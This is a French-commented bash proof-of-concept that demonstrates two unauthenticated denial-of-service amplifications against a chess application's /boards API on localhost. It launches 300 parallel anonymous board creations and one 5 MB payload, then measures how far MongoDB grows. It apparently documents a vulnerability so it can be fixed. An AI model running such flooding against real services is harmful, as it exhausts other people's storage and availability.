#!/usr/bin/env bash
# PoC DoS #2 — mesuré, pas destructif. Montre deux amplifications, SANS auth :
#   A) création illimitée de plateaux (débit)
#   B) payload non borné : un seul POST crée un document géant (ruleSet sans max)
# Usage: ./dos_poc.sh [http://localhost:8000]
set -euo pipefail
API="${1:-http://localhost:8000}"
CDIR="$(cd "$(dirname "$0")/../../../.." 2>/dev/null && pwd)"  # racine repo pour compose
REPO="path-to-your-repo"

mongo_eval() { docker compose -f "$REPO/compose.yaml" exec -T mongo \
  mongosh AnarChessDB --quiet --eval "$1"; }

echo "== État initial =="
before=$(mongo_eval 'db.boards.countDocuments({})')
echo "plateaux en base : $before"

echo
echo "== A) 300 créations SANS token, en parallèle =="
t0=$(python3 -c 'import time;print(time.time())')
seq 300 | xargs -P 20 -I{} curl -s -o /dev/null -X POST "$API/boards"
t1=$(python3 -c 'import time;print(time.time())')
after=$(mongo_eval 'db.boards.countDocuments({})')
python3 - "$t0" "$t1" "$before" "$after" <<'PY'
import sys
t0,t1,before,after=float(sys.argv[1]),float(sys.argv[2]),int(sys.argv[3]),int(sys.argv[4])
n=after-before; dt=t1-t0
print(f"+{n} plateaux en {dt:.2f}s  ->  {n/dt:.0f} plateaux/s (anonyme, sans limite)")
PY

echo
echo "== B) 1 SEUL POST anonyme avec un ruleSet de 5 Mo =="
big=$(python3 -c 'import json;print(json.dumps({"ruleSet":"A"*5_000_000}))')
code=$(printf '%s' "$big" | curl -s -o /tmp/dos_resp.json -w '%{http_code}' \
  -X POST "$API/boards" -H 'Content-Type: application/json' --data-binary @-)
bid=$(python3 -c 'import json;print(json.load(open("/tmp/dos_resp.json"))["boardId"])')
echo "HTTP $code  (201 = accepté)   boardId=$bid"
mongo_eval "print('taille document stocké : ' + (Object.bsonsize(db.boards.findOne({_id:'$bid'}))/1024/1024).toFixed(2) + ' Mo')"

echo
echo "== Impact disque =="
mongo_eval 'var s=db.stats(); print("dataSize total : " + (s.dataSize/1024/1024).toFixed(2) + " Mo pour " + db.boards.countDocuments({}) + " plateaux")'
